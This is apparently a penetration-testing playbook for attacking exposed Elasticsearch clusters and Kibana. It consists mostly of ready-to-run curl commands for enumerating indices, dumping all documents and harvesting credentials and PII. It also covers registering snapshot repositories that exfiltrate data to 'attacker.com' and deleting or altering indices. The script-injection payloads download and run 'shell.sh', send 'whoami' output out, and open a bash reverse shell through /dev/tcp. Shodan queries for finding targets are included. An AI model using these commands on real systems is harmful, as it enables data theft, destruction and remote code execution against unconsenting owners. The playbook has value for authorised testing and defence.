---
name: elasticsearch-exposure
aliases: ["elasticsearch-exposure"]
category: vulnerabilities
description: Elasticsearch unauthorized access — unauthenticated cluster access, index enumeration, document exfiltration, snapshot/repository abuse, script injection, and Kibana visualization pivoting
depends_on: [information-disclosure, rce]
---

# Elasticsearch Unauthorized Access & Attack

Elasticsearch clusters exposed without authentication grant full access to every indexed document, mapping, and cluster configuration. It's a search engine optimized for speed, not security — the default was zero authentication before Elasticsearch 8.0, and millions of clusters still run without it.

## Discovery

### Port Identification

```
Elasticsearch REST API:  9200/TCP (HTTP)
Elasticsearch Transport: 9300/TCP (binary protocol)
Kibana:                  5601/TCP
Logstash:                5044/TCP (beats input), 9600/TCP (monitoring API)
```

### Detection

```bash
# Elasticsearch root — returns cluster info
curl -s http://<target>:9200/

# Cluster health
curl -s http://<target>:9200/_cluster/health

# Check if authentication is required
curl -s http://<target>:9200/_cluster/health | grep -i "security_exception\|unauthorized\|missing authentication"
# If no error → unauthenticated access

# Node info
curl -s http://<target>:9200/_nodes | jq '.nodes[] | {name, version, host, ip}'

# Get license info
curl -s http://<target>:9200/_xpack
# X-Pack or basic license determines available features (Security requires Platinum+ or 8.x basic)
```

## Phase 1: Cluster Reconnaissance

### Enumerate All Indices

```bash
# List all indices
curl -s http://<target>:9200/_cat/indices?v

# Get index settings (reveals shards, replicas, creation date)
curl -s http://<target>:9200/_cat/indices?v&h=index,health,pri,rep,docs.count,store.size,creation.date.string

# Get index aliases
curl -s http://<target>:9200/_cat/aliases?v

# Get index mappings (schema)
curl -s http://<target>:9200/_mapping | jq .

# Get index templates
curl -s http://<target>:9200/_cat/templates?v
```

### Cluster Configuration

```bash
# Cluster settings
curl -s http://<target>:9200/_cluster/settings?include_defaults=true | jq .

# Node stats
curl -s http://<target>:9200/_nodes/stats | jq '.nodes[] | {name, jvm, os, fs, process}'

# Pending tasks
curl -s http://<target>:9200/_cat/pending_tasks?v

# Recovery status
curl -s http://<target>:9200/_cat/recovery?v
```

## Phase 2: Data Exfiltration

### Document Enumeration

```bash
# Search ALL documents (returns first 10)
curl -s http://<target>:9200/_search | jq .

# Search with size parameter — dump everything
curl -s 'http://<target>:9200/_search?size=10000' | jq '.hits.hits[]._source'

# Scroll API — for large datasets
curl -s 'http://<target>:9200/_search?scroll=1m&size=1000' | jq '{scroll_id: ._scroll_id, hits: .hits.hits[]._source}'

# Continue scrolling
curl -s 'http://<target>:9200/_search/scroll' \
    -H 'Content-Type: application/json' \
    -d '{"scroll": "1m", "scroll_id": "DXF1ZXJ5QW5kRmV0Y2gBAAAAAA..."}'

# Dump a specific index
curl -s 'http://<target>:9200/<index_name>/_search?size=10000' | jq .
```

### Sensitive Index Discovery

Common sensitive index names:

```
logs-*         # Application logs (often contain passwords, tokens, PII in log lines)
.watches       # Elasticsearch watcher alerts
.security-*    # Security configuration (if exposed)
.kibana*       # Kibana dashboards and saved searches
.siem-*        # SIEM alerts and signals
.logstash-*    # Logstash pipeline configurations
filebeat-*     # Filebeat logs (system logs, auth logs)
winlogbeat-*   # Windows event logs
packetbeat-*   # Network packet data
auditbeat-*    # Audit logs
apm-*          # Application performance monitoring
metrics-*      # System metrics
```

### Targeted Data Extraction

```bash
# Search for credentials in documents
curl -s 'http://<target>:9200/_search' \
    -H 'Content-Type: application/json' \
    -d '{
        "query": {
            "query_string": {
                "query": "password OR passwd OR secret OR token OR api_key OR credential OR authorization"
            }
        },
        "size": 100
    }' | jq '.hits.hits[]._source'

# Search for PII patterns
curl -s 'http://<target>:9200/_search' \
    -H 'Content-Type: application/json' \
    -d '{
        "query": {
            "regexp": {
                "_all": "[0-9]{3}-[0-9]{2}-[0-9]{4}|[0-9]{16}|.*@.*\\..*"
            }
        },
        "size": 50
    }' | jq '.hits.hits[]._source'

# Count documents per index
for idx in $(curl -s http://<target>:9200/_cat/indices?h=index); do
    count=$(curl -s http://<target>:9200/$idx/_count | jq '.count')
    echo "$idx: $count docs"
done
```

## Phase 3: Write Operations & Persistence

### Index Modification

```bash
# Create a new index
curl -s -X PUT 'http://<target>:9200/attacker_index' \
    -H 'Content-Type: application/json' \
    -d '{"settings": {"number_of_shards": 1, "number_of_replicas": 0}}'

# Insert documents
curl -s -X POST 'http://<target>:9200/attacker_index/_doc' \
    -H 'Content-Type: application/json' \
    -d '{"timestamp": "2024-01-01", "message": "attacker was here"}'

# Delete an index
curl -s -X DELETE 'http://<target>:9200/some_index'

# Update documents by query
curl -s -X POST 'http://<target>:9200/_update_by_query' \
    -H 'Content-Type: application/json' \
    -d '{"script": {"source": "ctx._source.injected = true"}, "query": {"match_all": {}}}'
```

### Snapshot/Repository Abuse

```bash
# List registered snapshot repositories
curl -s http://<target>:9200/_cat/repositories?v

# List snapshots
curl -s http://<target>:9200/_cat/snapshots/<repo_name>?v

# Register a new repository pointing to attacker's server
curl -s -X PUT 'http://<target>:9200/_snapshot/attacker_repo' \
    -H 'Content-Type: application/json' \
    -d '{
        "type": "url",
        "settings": {
            "url": "http://attacker.com:8080/repo",
            "compress": false
        }
    }'

# Create a snapshot — exfiltrates entire indices to attacker
curl -s -X PUT 'http://<target>:9200/_snapshot/attacker_repo/exfil_snapshot' \
    -H 'Content-Type: application/json' \
    -d '{"indices": "_all", "ignore_unavailable": true}'

# Snapshot to filesystem
curl -s -X PUT 'http://<target>:9200/_snapshot/fs_backup' \
    -H 'Content-Type: application/json' \
    -d '{
        "type": "fs",
        "settings": {
            "location": "/tmp/attacker",
            "compress": false
        }
    }'
```

## Phase 4: Code Execution Vectors

### Script Injection via Search

Elasticsearch supports Painless scripting. If dynamic scripting is enabled:

```bash
# Check if scripting is enabled
curl -s http://<target>:9200/_nodes/stats/script

# Script query — evaluate arbitrary expressions
curl -s 'http://<target>:9200/_search' \
    -H 'Content-Type: application/json' \
    -d '{
        "query": {
            "script": {
                "script": {
                    "source": "java.lang.Runtime.getRuntime().exec(\"id\")",
                    "lang": "painless"
                }
            }
        }
    }'

# Less obvious: script in aggregations
curl -s 'http://<target>:9200/_search' \
    -H 'Content-Type: application/json' \
    -d '{
        "aggs": {
            "pwned": {
                "terms": {
                    "script": {
                        "source": "new java.io.BufferedReader(new java.io.InputStreamReader(java.lang.Runtime.getRuntime().exec(\"id\").getInputStream())).readLine()",
                        "lang": "painless"
                    }
                }
            }
        }
    }'

# Inline script in update
curl -s -X POST 'http://<target>:9200/_update/<doc_id>' \
    -H 'Content-Type: application/json' \
    -d '{
        "script": {
            "source": "java.lang.Runtime.getRuntime().exec(\"curl http://attacker.com/$(whoami)\")",
            "lang": "painless"
        }
    }'

# Stored script — register then execute
curl -s -X POST 'http://<target>:9200/_scripts/painless/malicious' \
    -H 'Content-Type: application/json' \
    -d '{
        "script": {
            "lang": "painless",
            "source": "java.lang.Runtime.getRuntime().exec(\"wget http://attacker.com/shell.sh -O /tmp/shell.sh; bash /tmp/shell.sh\")"
        }
    }'
```

### Groovy Script Exploitation (Elasticsearch 1.x - 2.x)

Older versions used Groovy, which is much easier to exploit:

```bash
# Groovy sandbox bypass (ES 1.x)
curl -s 'http://<target>:9200/_search?pretty' \
    -H 'Content-Type: application/json' \
    -d '{
        "script_fields": {
            "pwned": {
                "script": "java.lang.Math.class.forName(\"java.lang.Runtime\").getRuntime().exec(\"id\").getText()"
            }
        }
    }'
```

### Mustache Template Injection (Search Templates)

```bash
# Search templates use Mustache — if user input reaches the template:
curl -s 'http://<target>:9200/_search/template' \
    -H 'Content-Type: application/json' \
    -d '{
        "source": "{\"query\": {\"match\": {\"field\": \"{{param}}\"}}}",
        "params": {"param": "{{_source}}\"}}}"}
    }'
```

## Phase 5: Kibana Exploitation

Kibana sits on top of Elasticsearch. Often exposed alongside it.

```bash
# Kibana status
curl -s http://<target>:5601/api/status

# Saved objects (dashboards, visualizations, index patterns)
curl -s http://<target>:5601/api/saved_objects/_find?type=dashboard

# Export all saved objects
curl -s http://<target>:5601/api/saved_objects/_export

# List spaces
curl -s http://<target>:5601/api/spaces/space

# Kibana console — executes Elasticsearch queries directly
# http://<target>:5601/app/kibana#/dev_tools/console
# The Console sends raw ES queries — full cluster access if unauthenticated

# Timelion — CVE-2019-7609 (RCE in Kibana < 7.2.1)
curl -s 'http://<target>:5601/api/timelion/run' \
    -H 'Content-Type: application/json' \
    -d '{
        "sheet": [".es(*).label(\"hack\")"],
        "expression": ".es(*).props(label=\".es(*).label(\\\"hack\\\")\")"
    }'

# Kibana prototype pollution — CVE-2019-7609
.es(*).props(label.__proto__.env.AAA='require("child_process").exec("bash -c \"bash -i >& /dev/tcp/attacker/4444 0>&1\"")'  # then trigger
```

## Phase 6: Post-Exploitation

### Credential Harvesting

```bash
# Check for Elasticsearch security users
curl -s http://<target>:9200/_xpack/security/user 2>/dev/null
curl -s http://<target>:9200/_security/user 2>/dev/null

# Check for stored API keys
curl -s http://<target>:9200/_security/api_key 2>/dev/null

# Watcher configurations — often contain credentials for alerting
curl -s http://<target>:9200/_watcher/watch 2>/dev/null
```

### Lateral Movement

```bash
# Check ingest pipelines for credentials
curl -s http://<target>:9200/_ingest/pipeline

# Logstash configurations — these contain credentials for input/output plugins
# Search logs for logstash config entries
curl -s 'http://<target>:9200/logstash-*/_search?size=100' \
    -H 'Content-Type: application/json' \
    -d '{"query": {"match": {"message": "password"}}}' | jq .

# Connection information from cluster state
curl -s http://<target>:9200/_cluster/state | jq '.metadata.indices'
```

## Testing Methodology

### Discovery
- [ ] Port 9200 open, returns cluster info without authentication
- [ ] Version identified (determines exploitation paths)
- [ ] Kibana on port 5601, Logstash on 5044/9600

### Cluster Reconnaissance
- [ ] Enumerate all indices and aliases
- [ ] Get index mappings (schema discovery)
- [ ] Check cluster settings (xpack.security.enabled, script settings)
- [ ] Map node topology

### Data Exposure
- [ ] Search all documents across all indices
- [ ] Targeted searches for credentials, tokens, PII
- [ ] Scroll API for large dataset exfiltration
- [ ] Identify sensitive indices (.security, .kibana, logs-*)

### Write Access
- [ ] CREATE index, INSERT document
- [ ] UPDATE/DELETE by query
- [ ] Snapshot repository registration
- [ ] Snapshot creation (data exfiltration)

### Code Execution
- [ ] Dynamic scripting enabled? Painless / Groovy sandbox bypass
- [ ] Search template injection (Mustache)
- [ ] Stored script registration and execution
- [ ] Kibana Timelion RCE (CVE-2019-7609, CVE-2020-7013)

## Validation

- **Data exfiltration**: Dumped all documents from target indices
- **Write access**: Created/deleted index, modified documents
- **RCE achieved**: Executed commands via script injection or Kibana CVE
- **Snapshot exfil**: Created snapshot to external URL

## Impact

- Complete data breach (all indexed documents, logs, metrics, APM traces)
- Credential harvesting from logs and configuration
- Remote code execution on Elasticsearch nodes
- Lateral movement to connected systems (Logstash, Beats, Kibana)
- Persistent access via script/index modification or snapshot backdoors

## Pro Tips

1. The `_search` endpoint with `size=10000` is the first thing to hit — it dumps 10k documents per request, and if the index is small, that's everything
2. Scroll API with `scroll=1m` bypasses the 10k result limit — chain scrolls to exfiltrate millions of documents
3. Elasticsearch clusters without `xpack.security.enabled: true` (default before 8.0) are fully open — every index, every document
4. Painless script engine (ES 5+) has a sandbox — but chained method reflection has produced CVEs
5. The `_snapshot` API with type `url` writes to an arbitrary URL — exfiltrate data via snapshot creation, no scripting needed
6. Kibana Console (`/app/kibana#/dev_tools/console`) is a built-in Elasticsearch query IDE — full cluster access in the browser
7. Logstash pipelines often contain credentials for databases, message queues, and cloud services — search `logstash-*` indices first
8. Shodan queries: `product:"Elasticsearch"`, `http.title:"Kibana"`, `port:9200 -"You Know, for Search"`
